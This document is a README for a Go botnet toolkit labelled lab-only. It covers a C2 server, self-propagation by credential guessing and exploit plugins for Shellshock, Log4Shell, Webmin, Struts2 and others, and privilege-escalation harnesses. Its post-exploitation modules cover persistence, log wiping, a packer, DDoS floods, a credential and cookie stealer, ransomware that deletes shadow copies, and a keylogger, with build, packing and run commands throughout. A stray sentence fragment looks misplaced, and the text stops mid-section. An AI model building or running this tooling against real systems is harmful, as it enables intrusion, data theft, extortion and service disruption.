# Atomic-Lab (Go)

Atomic-Lab is the Go implementation workspace created from the design report
`audit/Atomic-Mirai-Linux自动传播僵尸网络-Go技术设计报告.md` for isolated local
VM labs only. It does not modify the original `Atomic-Mirai` or `KryptonC2`
copies.

Documentation: [Protocol](docs/PROTOCOL.md) · [Architecture](docs/ARCHITECTURE.md) · [Testing guide](docs/TESTING.md).

## Current status (milestone 1)

Implemented and tested:

| Area | Package | Notes |
|---|---|---|
| ATM2 framing and messages | `internal/protocol` | 21-byte header (`ATM2` magic, version, 16-bit type, flags, seq, payload len), strict JSON payload decode, unit tests |
| Auth primitives | `internal/auth` | Argon2id password hashing/verification, secure tokens/nonces, bot HMAC challenge helper, token-bucket rate limiter |
| Secret vault | `internal/vault` | AES-256-GCM envelope encryption (nonce||ciphertext), key file auto-create (0600) or env hex key, tamper/wrong-key detection; tests |
| Artifact store | `internal/artifacts` | manifest.json + SHA-256 + Ed25519 signatures; `Put/List/Get/ReadVerified`; one-time short-lived download tokens; TLS download client; tamper/wrong-key/expiry tests |
| Configuration | `internal/config` | TOML load/parse into defaults, unknown-key rejection, structural validation, tests |
| Agent registry | `internal/hub` | thread-safe in-memory sessions, replacement on reconnect, non-blocking per-agent send queue, broadcast fan-out, idle sweep, concurrency test |
| SQLite persistence | `internal/store` | pure-Go `modernc.org/sqlite`, transactional migrations, users/API tokens/enrollments/agents/tasks/audit/exploit findings schema, tests |
| TLS agent gateway | `internal/gateway` | TLS 1.3, enrollment lookup, nonce challenge + HMAC verification, AUTH_OK/ERR, heartbeat ACK, task result persistence, offline marking; integration tests |
| HTTPS REST API | `internal/api` | Bearer token auth (SHA-256 hash storage), scope checks; agents/tasks/audit; propagation jobs create/list/get; assets/findings/plugins list; artifacts list + one-time download-token + token-authenticated download; admin users CRUD/patch and API tokens create/list/revoke; `/metrics` snapshot; `Idempotency-Key` persisted response replay for POST tasks/jobs (migration v3); audit logging; httptest tests |
| Admin SSH entry | `internal/admin` | public-key-only SSH server, authorized key comment→C2 username mapping, RBAC; commands `status/agents/agent/tasks/task/create/cancel/users/audit` plus `user list/create/reset-password/disable/enable/role/remove` and `token create/list/revoke`; audit logging; tests |
| Go Linux agent | `internal/agent`, `cmd/agent` | TLS 1.3 SPKI pin verification, enrollment HMAC registration, heartbeat ACK tracking, idempotency cache, TTL/cancel, panic recover, 1 MiB output limit; tasks `noop`/`ping`/`telemetry`/`local_privesc_check` (read-only OS/kernel candidate list)/`local_privesc_run` (disabled by default; built-in Linux Dirty Pipe lab harness for CVE-2022-0847 + external `PrivescHarnessDir/<CVE>` for other local-privesc CVEs)/`update` (download + SHA-256 + Ed25519 verify + stage, no hot-swap); jittered reconnect; e2e + unit tests |
| Credential propagation | `internal/propagation` | fail-closed CIDR scope + protected IPs; SSH connector (`x/crypto/ssh`, password auth, TOFU host key store, Run/Upload via base64); Telnet connector (IAC negotiation, login/password/shell prompt state machine, marker-based Run, base64 Upload); Engine dispatch/credential loop; mock SSH/Telnet loopback tests |
| Artifact delivery & jobs | `internal/propagation/artifact.go`, `job.go`, `cmd/propagator` | artifact SHA-256 manifest, upload→remote `sha256sum` verification→`nohup` start→cleanup on failure; CIDR expansion; concurrent job runner with bounded workers, status classification and redacted report; standalone `propagator.exe` CLI (requires `-allowed-cidrs`) |
| Worker RPC + worker | `internal/propagatorrpc`, `cmd/propagator-worker` | mTLS HTTPS JSON RPC (client cert required, CN bound to worker_id); lease/heartbeat/results; atomic lease/expiry reclaim; report upserts assets + findings + job stats/final state; **`mode=exploit` via plugin registry** (check-only default; findings uploaded; shell-capable Executors can Deliver); worker can fetch `artifact_id` from C2 API via one-time token and verify SHA-256 + Ed25519 signature; gateway registration marks matching delivered assets online |
| Auto lab-autopilot | `cmd/propagator-worker/auto.go` | `mode=auto`: scoped TCP port probe (default common ports) → protocol inference → all/specified exploit plugins check (exploit only when `check_only=false`) → optional credential propagation on SSH/Telnet → optional artifact delivery; reports `auto_probed/open_ports/no_open_ports` stats. Intended for isolated lab automation only. |
| C2 pipeline scheduler | `internal/autopilot` + `[autopilot]` config | Optional lab-only continuous pipeline: when enabled, C2 creates one active `mode=auto` job per cycle (interval_sec, CIDRs, ports, plugin_ids, check_only, artifact_id); worker executes it and reports assets/findings; `follow_discovered_subnets=true` appends `/24` of online assets to next cycle (worker allowed-cidrs still enforced). Keep disabled outside disposable lab. |
| External automation / stress / IRC modules | `internal/automation`, `internal/ircbot`, `internal/stress`, `internal/labmodules` | Scope-guarded wrappers for masscan/zmap/hydra/medusa (external binaries), Shodan/Censys API clients (API keys, scope-filtered results), minimal IRC command channel, lab HTTP stress generator (capped), and `c2-tool lab-modules` status listing. Miner is intentionally deferred (descriptor-only). Persistence, anti-forensics/packing, multi-vector stress, credential theft, ransomware simulation and keylogging are implemented in the post-exploitation modules below. |
| Lab certificates | `internal/labcert` | self-signed ECDSA P-256 server certificate generator + SPKI SHA-256 pin, TLS 1.3 config loader |
| C2 binaries | `cmd/c2`, `cmd/c2-tool` | `c2` starts agent TLS gateway + HTTPS API + Admin SSH, optional mTLS RPC/artifact store, logs JSON/text to stderr and optional `log.file`; `c2-tool` bootstraps admin, API tokens, enrollments, lab certs, RPC certs, jobs, artifacts, encrypted credential profiles |
| Exploit plugin framework | `internal/propagation/exploit` | `ExploitPlugin`/`Executor` interfaces, registry, concurrent enumerator with check-only default, callback-based lab reference plugin |
| Reference custom exploit plugin | `internal/propagation/exploit/filedump_142.go` | Fictional **FileDump 1.4.2 :9999** service: benign version fingerprint -> read-only Check -> `X-Name` overflow payload -> reverse callback -> `ConnExecutor` (`Run`/`Upload`/`Close`) |
| Redis unauthorized plugin | `internal/propagation/exploit/redis_unauth.go` | `V-20-redis-unauthorized`: RESP PING/INFO fingerprint, read-only auth check, safe `SET/GET/DEL` unauthenticated write primitive + `RedisExecutor`; mock Redis tests (open vs NOAUTH) |
| Redis Lua sandbox escape (CVE-2022-0543) | `internal/propagation/exploit/redis_lua.go` | `V-22-redis-lua-sandbox`: Linux Debian/Ubuntu Redis; read-only `EVAL` probe for reachable `package.loadlib`, then loads `luaopen_io` from candidate `liblua5.1` paths and returns `redis-lua-rce` Executor (Run via `io.popen`, base64 Upload); mock RESP server tests cover vulnerable, patched (`SAFE`), candidate-path iteration and NOLIB fallback |
| Webmin command injection (CVE-2019-15107) | `internal/propagation/exploit/webmin_15107.go` | `V-23-webmin-15107`: Linux Webmin 1.890-1.920 expired-password mode; `MiniServ` HTTP fingerprint over TLS (self-signed lab client), echo-marker check via `password_change.cgi` `old=test\|cmd`, `webmin-cve-2019-15107` HTTP Executor (Run/Upload); mock vulnerable/patched + TLS tests |
| vsftpd 2.3.4 backdoor (CVE-2011-2523) | `internal/propagation/exploit/vsftpd_backdoor.go` | `V-24-vsftpd-234-backdoor`: Linux FTP banner fingerprint, banner-only Check (trigger not sent), Exploit sends `USER anonymous:)`/`PASS` then connects the backdoor shell (default TCP 6200, option `backdoor_port`), returns `vsftpd-backdoor` line-protocol Executor (Run/Upload); mock FTP + backdoor shell tests |
| Docker API unauthorized plugin | `internal/propagation/exploit/docker_api.go` | `V-21-docker-api-unauthorized`: `/version` fingerprint, read-only Check, lab Exploit creates privileged host-network container with `/:/host` bind, returns `DockerExecutor` (exec run + upload + force-remove on Close); protected API returns 401 and is not vulnerable; httptest mock tests |
| Shellshock plugin | `internal/propagation/exploit/shellshock.go` | `V-01-shellshock` (CVE-2014-6271): benign CGI path fingerprint, echo-marker active Check via User-Agent/Referer function import, stateless `ShellshockExecutor` (Run/Upload via per-request HTTP command), patched-vs-vulnerable mock CGI tests |
| Apache RCE plugin | `internal/propagation/exploit/apache_rce.go` | `V-05-apache-2449-42013` (CVE-2021-41773 / CVE-2021-42013): Apache 2.4.49/2.4.50 fingerprint, raw HTTP path-traversal read-only Check (`/etc/hostname`), lab CGI `/bin/sh` `ApacheExecutor` (Run/Upload via traversal HTTP), raw TCP mock vuln/patched tests |
| Log4Shell plugin | `internal/propagation/exploit/log4shell.go` | `V-10-log4shell` (CVE-2021-44228): benign HTTP fingerprint, ephemeral callback listener Check injecting JNDI lookup into query/headers, callback-confirmed vulnerable; Exploit honestly returns `lab_harness_required` (no LDAP/class-loading harness bundled), mock callback/non-callback tests; supports per-scan `PayloadSpec` via `PayloadConfigurable` |
| Ghostcat plugin | `internal/propagation/exploit/ghostcat.go` | `V-12-ghostcat` (CVE-2020-1938): AJP13 CPING/CPONG fingerprint, ForwardRequest with a normal `req_uri` (`/index.txt`) plus the three `javax.servlet.include.*` attributes required by real Tomcat for `/WEB-INF/web.xml` include dispatch (CVE-2020-1938); reports vulnerable only on returned web.xml; Exploit honestly returns `vulnerable_file_read` without a verified writable deployment path/RCE; raw TCP mock AJP vuln/patched tests |
| Struts2 S2-045 plugin | `internal/propagation/exploit/struts2.go` | `V-06-struts2-045` (CVE-2017-5638): benign HTTP fingerprint, non-destructive echo-marker OGNL Content-Type Check, lab `Struts2Executor` (HTTP OGNL command Run/Upload, Kind `struts2-ognl-http`), mock vulnerable/patched tests |
| Drupalgeddon2 plugin | `internal/propagation/exploit/drupal.go` | `V-07-drupalgeddon2` (CVE-2018-7600): Drupal fingerprint (`X-Generator`/body), non-destructive echo-marker form-API Check, lab `DrupalExecutor` (form-API Run/Upload, Kind `drupalgeddon2-http`), mock vulnerable/patched tests |
| OpenSSH regreSSHion plugin | `internal/propagation/exploit/openssh_regresshion.go` | `V-13-openssh-regresshion` (CVE-2024-6387): raw SSH banner fingerprint, banner candidate Check (OpenSSH 8.5p1–9.7p1 upstream range, confidence 0.5 + vendor-patch warning), Exploit honestly returns `lab_harness_required` (no fake RCE), mock banner tests; auto mode default SSH port 22 picks it up |
| Enumerator CLI | `cmd/enumerator` | Check-only by default; `-exploit` explicitly enables the exploit stage; `-run` executes a command via the obtained Executor |

Not yet implemented (remaining future work): Spring4Shell plugin,
Agent hot-swap update rollout, Prometheus text
`/metrics`, and a real VM + `go test -race` run (see `docs/LAB-VM.md` for the
manual VM procedure; this build machine has no gcc/CGO).

Operations and lab guides: `docs/OPERATIONS.md` (keys/config/backup/monitoring),
`docs/LAB-VM.md` (Host-only VM end-to-end procedure), `docs/PLUGIN-DEV.md`
(plugin authoring), `docs/LINUX-VULNS.md` (recent Linux CVE candidates and
mapping), `docs/GITHUB-TOOLS.md` (curated GitHub Linux enumerate/exploit tools),
`CHANGELOG.md`.
(create/remove/reset), task orchestration beyond immediate dispatch, and full
`-race` CI (needs cgo/gcc).

## Post-exploitation modules (lab-only, behind one explicit switch)

All modules below are compiled into the agent but gated: by default every task
returns `ERR_POST_EXPLOIT_DISABLED`. Start the agent with
`-enable-post-exploit` (or `ATOMIC_ENABLE_POST_EXPLOIT=1`) only inside a
disposable lab VM. Destructive tasks (`ransom_encrypt`/`ransom_decrypt`,
`evasion_clean`, `evasion_timestomp`) additionally require every resolved target
to live under `-post-exploit-roots` (comma-separated absolute directories,
`ATOMIC_POST_EXPLOIT_ROOTS`); when unset the only allowed root is the OS temp
directory, so a bare `-enable-post-exploit` can never touch home/system paths.
`c2-tool lab-modules` reports the implementation status of
each module. **Mining was explicitly deferred and is not implemented in this
build** (no miner/cryptocoin code is bundled).

| Area | Package / command | Tasks / behaviour |
|---|---|---|
| Persistence | `internal/persist` | Linux: `/etc/cron.d/<name>` (`@reboot` + schedule), `/etc/systemd/system/<name>.service` + `multi-user.target.wants` symlink, `/etc/rc.local` hook, shell startup files `~/.bashrc`/`~/.profile`/`~/.zshrc` (`profile`), systemd `--user` unit + `default.target.wants` (`userunit`), per-user crontab via `crontab -` (`usercron`, works without root), XDG `~/.config/autostart/<name>.desktop`, SSH `authorized_keys`; Windows: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` value, `schtasks` ONLOGON task, and a per-user Startup-folder `<name>.cmd` launcher (`startup`). Tasks: `persist_install`, `persist_status`, `persist_uninstall` (payload: `methods`, `name`, `binary`, `args`, `interval`, `user`, `home_dir`, `public_key`, optional `root` prefix for testing). |
| Evasion / anti-forensics | `internal/evasion` | `evasion_check`: anti-debug probes (Linux `TracerPid`, parent tracer, `LD_PRELOAD`, maps; Windows `IsDebuggerPresent`, `CheckRemoteDebuggerPresent`, `NtQueryInformationProcess` DebugPort/DebugObjectHandle/DebugFlags), anti-VM (DMI/BIOS/CPU hypervisor flag, MAC OUI, drivers, services) and sandbox artifacts. `evasion_clean`: zero-overwrite then delete auth/syslog/wtmp/btmp/history files, `journalctl --rotate --vacuum-time=1s` on Linux, `wevtutil cl` on Windows. `evasion_timestomp`: mtime/atime (+ NTFS creation time). `evasion_masquerade`: `prctl(PR_SET_NAME)` + argv rewrite. |
| Packer / crypter | `internal/pack`, `cmd/packer`, `cmd/loader` | AES-256-GCM container with scrypt-derived key; `packer` appends it to the `loader` stub, optionally inserting random padding between stub and container (`-pad N`, defeats fixed-offset carving). At runtime the stub reads its own image, decrypts and executes the payload: Linux from an anonymous `memfd_create` fd via `/proc/self/fd/N` with an unlinked-temp-file fallback; Windows from a random temp file removed afterwards. Key comes from `ALPK_KEY`, `--alpk-key`, or `-ldflags "-X main.defaultKey=..."`. |
| DDoS / stress | `internal/stress`, `cmd/stress` | Scope-guarded vectors: `http` (GET/POST/PUT/..., random bodies and headers), `udp`, `tcp`, `slowloris` (incomplete header blocks), `dnsq` (random-subdomain DNS query flood / NXDOMAIN pressure over UDP), `syn` (raw IPv4 socket, Linux, root/CAP_NET_RAW), plus ToxNetV2-derived direct-fire protocol UDP vectors `teamspeak`, `raknet`, `openvpn`, `vse` (fixed wire shape, no spoofing/reflection). Caps: concurrency 256, duration 5m, attempts 10M. Agent task `attack` requires `allowed_cidrs`. |
| Credential theft | `internal/stealer` | `harvest_credentials`: `/etc/passwd` + `/etc/shadow` hashes, SSH private keys, `.aws`/`.azure`/`.config/gcloud`/`.kube`/`.docker` and other credential files, shell/PowerShell histories, sensitive environment variables, wallet/keystore/kdbx/pem material from `extra_dirs`, and Chromium `Login Data` saved passwords plus `Cookies` (including stripping the SHA-256(host_key) prefix from modern v10 cookie plaintext). Windows: DPAPI-unprotects `Local State` OSCrypt key and AES-256-GCM-decrypts `v10/v11` blobs, with legacy DPAPI fallbacks. Linux: legacy `v10` AES-128-CBC `peanuts` key. On a real Windows host (`root` empty) `Harvest` additionally enumerates Windows Credential Manager generic/domain-visible entries via `CredEnumerateW`; the returned `CredentialBlob` is already decrypted for the owning user. |
| Ransomware simulation | `internal/ransom`, `cmd/ransom` | Per-file random AES-256-GCM key wrapped with RSA-2048-OAEP-SHA256; ciphertext `*.atomiclocked` (header `ALRAN1`, wrapped key, original mode, nonce, sealed data); `README_RECOVERY.txt` note with key fingerprint. `DecryptDir` / `ransom decrypt` restores every file byte-for-byte with the private key. Agent tasks `ransom_encrypt` (writes the RSA private key to the agent's `-ransom-key-dir`, default `os.TempDir()/atomic-lab-ransom-keys`, and returns its path for lab recovery; restrict targets with `-post-exploit-roots`) and `ransom_decrypt`. Optional `disable_recovery` (`-disable-recovery` on the CLI) additionally clears Windows shadow copies (`vssadmin delete shadows /all /quiet`), disables automatic repair (`bcdedit /set recoveryenabled No`) and clears the VSS event log — best effort, admin only, and only for disposable lab VMs. |
| Keylogger | `internal/keylog` | Windows: `GetAsyncKeyState` edge polling, `ToUnicodeEx` with the foreground window thread's keyboard layout and modifier state, special keys, foreground window titles, and clipboard snapshots (`GetClipboardSequenceNumber` + `CF_UNICODETEXT`, logged as timestamped `[clipboard]` blocks). Linux: reads evdev `/dev/input/event*` keycodes with Shift/Caps translation and polls the clipboard through `xclip`/`wl-paste` when available. Buffered log flushed every second to a 0600 file. Tasks `keylog_start` (optional `"clipboard": true`), `keylog_stop`, `keylog_dump` (id = keylogger handle). |

### Capability contract and detection baseline

The gateway persists each agent's `HELLO.caps` in `agents.capabilities`. When
`POST /api/v1/tasks` targets an agent with recorded capabilities, task types the
agent did not advertise are rejected with `400 agent_unsupported_task`; for
`target_selector:"all"`, incapable agents are filtered out (400 if none remain).
Agents with no recorded caps (legacy records) are treated as compatible. The
offline detection baseline can be generated with
`.\scripts\detect-bench.ps1 [-RulesDir <rules>] [-OutFile detect-report.json]`
(records artifact hashes and uses external `capa`/`yara` when installed; see
`docs/ATTACK-COVERAGE.md`).

### Task leases, offline delivery and signed C2 failover

Tasks created via `POST /api/v1/tasks` are expanded into per-agent `task_assignments`
rows (explicit agent id even when offline; `target_selector:"all"` snapshots known
agents). Current agents advertise `HELLO.caps` `task_lease_v1`: after registration and
on each heartbeat tick they send `TASK_POLL` (`0x0024`), receive `TASK_ASSIGN` frames
carrying `lease_id`/`attempt`/`execution_deadline`, acknowledge `TASK_ACCEPT`, and their
`TASK_RESULT` is applied only if it matches the active lease/attempt. Duplicate results
are idempotent; stale/conflicting results cause zero writes. Lease expiry requeues
unaccepted or safe tasks up to 3 attempts; accepted side-effect tasks go to
`needs_reconcile` instead of re-running. Tasks expire per TTL; cancel marks all
non-terminal assignments `cancelled`. Legacy agents without the capability keep the
old direct-update path.

For multi-endpoint C2 failover build an Ed25519-signed bundle
(`internal/rendezvous`, payload `{version, epoch, not_after, endpoints:[{name,address,
priority,spki_pin}]}`) and start the agent with `-rendezvous-file <path>
-rendezvous-pubkey <hex>` (env `ATOMIC_RENDEZVOUS_FILE` / `ATOMIC_RENDEZVOUS_PUBKEY`;
ldflags `defaultRendezvousFile` / `defaultRendezvousPubKey`). The agent tries pinned
endpoints in priority order, skips dial/TLS/pin failures, and never falls back to
plaintext or an unpinned endpoint. Without a bundle it uses the legacy `-c2` + `-pin`
configuration unchanged. See `docs/PROTOCOL.md` for frame details and
`docs/ATTACK-COVERAGE.md` for the ATT&CK mapping baseline.

### Credential policy and built-in default pack

Credential attempts can be bounded without changing legacy behaviour (zero = old
semantics): worker flags `-cred-max-attempts`, `-cred-delay-ms`,
`-cred-backoff-base-ms`, `-cred-backoff-max-ms`, `-cred-stop-on-success`,
`-cred-lockout-sec`, `-cred-max-unknown-errors`, or per-job
`spec_json.credential_policy` (`max_attempts_per_target`, `per_target_delay_ms`,
`backoff_base_ms`, `backoff_max_ms`, `stop_on_success`, `lockout_cooldown_sec`,
`max_unknown_errors`). `POST /api/v1/propagation/jobs` accepts the same
`credential_policy` object. A built-in 68-entry lab default credential pack
(`internal/credpack`, telnet/ssh/http/ftp, weighted, metadata + sha256) can be
added with `-cred-pack` (usable without `-username/-password`); explicit
`-profile`/credentials are still supported and take precedence in the list.
Lockout cooldown is in-memory per worker process.

Agent task idempotency: `TaskAssign.idempotency_key` (when set) is the primary
dedupe key; results echo `idempotency_key`/`lease_id`. Set
`ATOMIC_LAB_TASK_JOURNAL=<file>` to enable a bounded persistent result journal
(JSONL, 512 entries, 0600) so idempotent results survive agent restarts.

### Core agent profile (`-tags atomiccore`)

For constrained targets and router architectures, `go build -tags atomiccore ./cmd/agent`
produces a smaller agent that omits the post-exploitation modules (`internal/stealer`,
`ransom`, `keylog`, `persist`, `evasion`, `stress`). It keeps the C2 session, heartbeat,
`noop`/`ping`/`telemetry`, `local_privesc_check`/`local_privesc_run`, and `update`.
Post-exploitation task types return `ERR_POST_EXPLOIT_UNAVAILABLE`. Because the
`modernc.org/sqlite` dependency is dropped with the stealer, this profile builds
for MIPS:

```powershell
.\scripts\build-all.ps1 -Matrix
# -> bin\agent-core-linux-amd64  (~7.5 MB, vs ~12.3 MB full)
# -> bin\agent-core-linux-mips   (GOMIPS=softfloat)
# -> bin\agent-core-linux-mipsle (GOMIPS=softfloat)
```

Built-in local privilege-escalation harnesses still require Linux and are gated by
`-enable-privesc-run` as described in `docs/LINUX-VULNS.md` section 6.

Built-in local privilege escalation exploit harnesses (Linux, still gated by
`-enable-privesc-run`): `local_privesc_run {"cve":"CVE-2022-0847"}` Dirty Pipe
SUID page-cache overwrite (default linux/amd64 build), `{"cve":"CVE-2021-4034"}`
PwnKit pkexec GCONV_PATH exploit with an embedded gconv module (linux/amd64 and
linux/arm64), and `{"cve":"CVE-2019-14287"}` sudo `-u#-1` uid-confusion attempt.
Each reports `ok` only after verifying a root-owned marker / `uid=0(root)`
output and otherwise returns `ERR_HARNESS_FAILED`; heavier kernel/heap LPEs
still use `PrivescHarnessDir/<CVE>`. See `docs/LINUX-VULNS.md` section 6.

Standalone lab CLIs (built into `bin/`). Rebuild everything reproducibly with
`scripts/build-all.ps1` (`-PackKey '<passphrase>'` additionally produces
`bin/agent-linux-amd64.packed`):

```powershell
# all Windows binaries + Linux agent/loader/stress (trimpath, stripped symbols)
.\scripts\build-all.ps1
# also cross-compile full agents for linux/386, armv5, armv7, arm64 and build
# the stealer-free core profile: agent-core-linux-amd64, agent-core-linux-mips,
# agent-core-linux-mipsle (mips/mipsle full builds are blocked by modernc sqlite)
.\scripts\build-all.ps1 -Matrix
.\scripts\build-all.ps1 -PackKey '<passphrase>'
# encrypted/packed Linux agent (loader executes payload from memfd; no plaintext agent on disk)
$env:ALPK_KEY = "<passphrase>"
.\bin\packer.exe -stub bin\loader-linux-amd64 -in bin\agent-linux-amd64 -out bin\agent-linux-amd64.packed -key $env:ALPK_KEY

# multi-vector stress (fail-closed without allowed CIDRs)
.\bin\stress.exe -vector udp -targets 127.0.0.1:9000 -allowed-cidrs 127.0.0.0/8 -concurrency 4 -duration 5s -max-requests 1000

# ransomware simulation + recovery on a disposable directory (keep the key outside the target)
.\bin\ransom.exe keygen -out keys\priv.pem -pub keys\pub.pem
.\bin\ransom.exe encrypt -dir C:\lab\victim -pub keys\pub.pem
.\bin\ransom.exe decrypt -dir C:\lab\victim -key keys\priv.pem
```

Example agent invocation in the lab VM:

```bash
./agent-linux-amd64 -c2 192.168.56.10:1995 -enroll-id enr_... -enroll-token ... \
  -pin <spki_pin_hex> -enable-post-exploit -ransom-key-dir /tmp/lab-keys \
  -post-exploit-roots /tmp/lab-impact
```

### Bootstrapped artifact (delivery → automatic registration)

Propagation artifact delivery launches the uploaded binary as a bare
`nohup <path>` with no arguments/environment. To make that binary register on
its own, compile the C2 address, enrollment id/token and SPKI pin into the
agent with `-ldflags -X`:

```powershell
.\scripts\build-bootstrapped-agent.ps1 -C2 192.168.56.10:1995 `
  -EnrollID enr_... -EnrollToken <enrollment-token> -Pin <spki_pin_hex> `
  -GOOS linux -GOARCH amd64
# -> bin\agent-bootstrapped-linux-amd64
.\bin\c2-tool.exe artifact-add -dir artifacts -key secrets\artifact-signing.key `
  -id agent-linux-amd64 -version 0.2.0 -goos linux -goarch amd64 `
  -file .\bin\agent-bootstrapped-linux-amd64
```

Flags and `ATOMIC_*` environment variables still override the compiled
defaults. The embedded enrollment token is a secret at rest in the binary: use
a dedicated, limited-use enrollment for lab delivery. The same flags work for
other GOOS/GOARCH combinations (the script forwards `-GOARM` to arm builds).

## Toolchain on this machine

A portable Go 1.27.5 toolchain was extracted to `../.tools/go`. If the
execution policy blocks dot-sourcing `scripts/goenv.ps1`, load it for the
current process only:

```powershell
Set-ExecutionPolicy -Scope Process Bypass
. .\scripts\goenv.ps1
go version
go test ./...
go build ./...
```

Alternatively set `GOROOT`, `GOPATH`, `GOMODCACHE`, `GOCACHE`, `GOPROXY`, and
prepend `%GOROOT%\bin` to `PATH` manually, as shown in `scripts/goenv.ps1`.

## Quick demonstration: custom enumerator + exploit

The unit tests include a local mock FileDump 1.4.2 target that simulates the
stack-smash control-flow hijack by reading the callback descriptor appended
after the 1024-byte `X-Name` padding. The mock target does **not** perform a real
memory corruption; it exists only to verify the plugin/enumerator/Executor
pipeline.

```powershell
. .\scripts\goenv.ps1
go test -v ./internal/propagation/exploit
go build -o bin\enumerator.exe ./cmd/enumerator

# Check-only enumeration of an isolated lab target on 127.0.0.1:9999:
.\bin\enumerator.exe -targets 127.0.0.1:9999 -plugins V-FileDump-1.4.2-stack-overflow

# Explicit exploit stage against an isolated lab target, then run a command via the callback Executor:
.\bin\enumerator.exe -targets 127.0.0.1:9999 -exploit -run id
```

`-targets` accepts `host:port` values; `-cidr` accepts an IPv4 CIDR with
`-port` (capped at 4096 addresses). `-exploit` is off by default. All tests use
loopback sockets only and do not contact external hosts.

## Running the C2 milestone

```powershell
. .\scripts\goenv.ps1
go build -o bin\c2.exe ./cmd/c2
go build -o bin\c2-tool.exe ./cmd/c2-tool

.\bin\c2-tool.exe certgen -cert certs\c2-server.crt -key certs\c2-server.key -hosts "127.0.0.1,localhost"
Copy-Item configs\c2.example.toml configs\c2.toml
.\bin\c2-tool.exe bootstrap-admin -db data\c2.sqlite3 -username admin
.\bin\c2-tool.exe create-token -db data\c2.sqlite3 -name lab-admin -scopes admin -ttl-hours 24
.\bin\c2-tool.exe create-enrollment -db data\c2.sqlite3 -name lab -max-uses 10 -ttl-hours 72
.\bin\c2-tool.exe sshkey -out configs\admin_ed25519_key -comment admin
# append the printed public line to configs\admin_authorized_keys
ssh -i configs\admin_ed25519_key -p 2222 admin@127.0.0.1

# Start TLS agent gateway (127.0.0.1:1995) + HTTPS API (127.0.0.1:8443) + Admin SSH (127.0.0.1:2222)
.\bin\c2.exe -config configs\c2.toml

# On the lab host, run the agent with the printed enrollment id/token and cert pin:
$env:ATOMIC_C2="127.0.0.1:1995"; $env:ATOMIC_ENROLL_ID="enr_..."; $env:ATOMIC_ENROLL_TOKEN="..."; $env:ATOMIC_SERVER_PIN="<spki_pin_sha256>"
.\bin\agent.exe
```

`create-token` prints the bearer token once; only its SHA-256 hash is stored.
`create-enrollment` prints the enrollment token once and its SHA-256 hash,
which is the HMAC key used to verify the agent's challenge response.
`cmd/agent` supports `noop` and `ping` tasks in this milestone; unsupported
types return `ERR_UNSUPPORTED_TASK` rather than crashing.

### Standalone lab propagation job

```powershell
# login-only check against one lab target (no upload):
$env:ATOMIC_LAB_PASSWORD="<lab-password>"
.\bin\propagator.exe -targets 127.0.0.1:2222 -protocol ssh -username labuser `
  -allowed-cidrs 127.0.0.0/8 -protected-ips 127.0.0.2 -concurrency 2

# with an artifact: upload -> remote sha256sum verify -> nohup start
.\bin\propagator.exe -cidr 192.168.56.0/28 -ports 22 -protocol ssh -username labuser `
  -allowed-cidrs 192.168.56.0/24 -artifact .\bin\agent.exe -concurrency 4
```

Note: choose your own lab addresses/allow-list; protected IPs are excluded.
Empty `-allowed-cidrs` always fails closed. The standalone `cmd/propagator` is
useful for quick checks; `cmd/propagator-worker` below leases jobs from C2.

### C2-connected worker (mTLS RPC)

```powershell
# 1. Generate internal CA + RPC server cert + worker client cert (CN=worker-1)
.\bin\c2-tool.exe rpccerts -dir certs -hosts "127.0.0.1,localhost" -client-cn worker-1

# 2. Create a pending propagation job in the C2 database
.\bin\c2-tool.exe create-job -db data\c2.sqlite3 -name lab-job `
  -cidrs 192.168.56.0/30 -ports 22 -protocol ssh -targets 192.168.56.21 -concurrency 2
.\bin\c2-tool.exe list-jobs -db data\c2.sqlite3

# 3. Start C2 (will enable mTLS RPC listener 127.0.0.1:7443 when certs exist)
.\bin\c2.exe -config configs\c2.toml

# 4. Start worker on the lab propagation host
$env:ATOMIC_LAB_PASSWORD="<lab-password>"
.\bin\propagator-worker.exe -rpc-url https://127.0.0.1:7443 `
  -rpc-cert certs\worker.crt -rpc-key certs\worker.key -rpc-ca certs\internal-ca.crt `
  -worker-id worker-1 -allowed-cidrs 192.168.56.0/24 `
-username labuser -artifact .\bin\agent.exe -once
```

Exploit-mode job example (check-only by default; pass `-check-only=false` to enable exploitation):

```powershell
.\bin\c2-tool.exe create-job -db data\c2.sqlite3 -name exploit-demo -mode exploit `
  -cidrs 127.0.0.0/32 -ports 80 -protocol http -plugin-ids V-01-shellshock `
  -check-only=true -targets 127.0.0.1:80 -concurrency 2
```

Auto lab-autopilot job example (probe + find + optional exploit; keep check-only unless in a disposable lab):

```powershell
.\bin\c2-tool.exe create-job -db data\c2.sqlite3 -name auto-lab -mode auto `
  -cidrs 192.168.56.0/24 -ports 22,80,443,8009,9999,6379,2375,8080 `
  -concurrency 8 -check-only=true -artifact-id agent-amd64
# Change -check-only=true to false to enable exploitation in an isolated lab.
```

Continuous lab pipeline example (in `configs/c2.toml`):

```toml
[autopilot]
enabled = true
interval_sec = 60
cidrs = ["192.168.56.0/24"]
ports = [22, 23, 80, 443, 8009, 9999, 6379, 2375, 8080, 8443, 8888, 2222]
plugin_ids = []
check_only = true          # set false only in a disposable lab
concurrency = 8
artifact_id = "agent-amd64"
name_prefix = "auto-pipeline"
follow_discovered_subnets = false  # true: append /24 of online assets next cycle
shodan_queries = []          # env SHODAN_API_KEY required; results filtered by scope
censys_queries = []          # env CENSYS_API_ID + CENSYS_API_SECRET required
max_targets = 8192
discovery_cache_sec = 300
```

Flow: C2 queues `mode=auto` job → Worker leases it → TCP probe → plugins/credentials →
artifact delivery → Agent registers → assets online → next scheduled cycle. Worker's
`-allowed-cidrs`/`-protected-ips` remain the hard scope boundary; this is a lab
pipeline, not a public-internet botnet.

Artifact store workflow:

```powershell
.\bin\c2-tool.exe artifact-keygen -dir secrets
.\bin\c2-tool.exe artifact-add -dir artifacts -key secrets\artifact-signing.key `
  -id agent-amd64 -version 0.2.0 -goos linux -goarch amd64 -file .\bin\agent-linux-amd64
# create-job with -artifact-id agent-amd64; C2 serves the artifact when
# [artifacts] dir/public_key_file exist in configs\c2.toml.
# worker can fetch it using:
#   -api-url https://127.0.0.1:8443 -api-ca certs\c2-server.crt -api-token <bearer>
#   -artifact-pub secrets\artifact-signing.pub
```

Worker protocol comes from the job's `protocol` field. Use `-profile` instead
of `-username/-password` for vault-encrypted credentials. When the worker
reports an asset as `delivered` and the agent later registers with a matching
source IP, `internal/gateway` marks that asset `online` with the agent id.

## Reference plugin design: FileDump 1.4.2

`internal/propagation/exploit/filedump_142.go` is the Go equivalent of the
user-supplied "custom 0day enumerator + exploit" sketch:

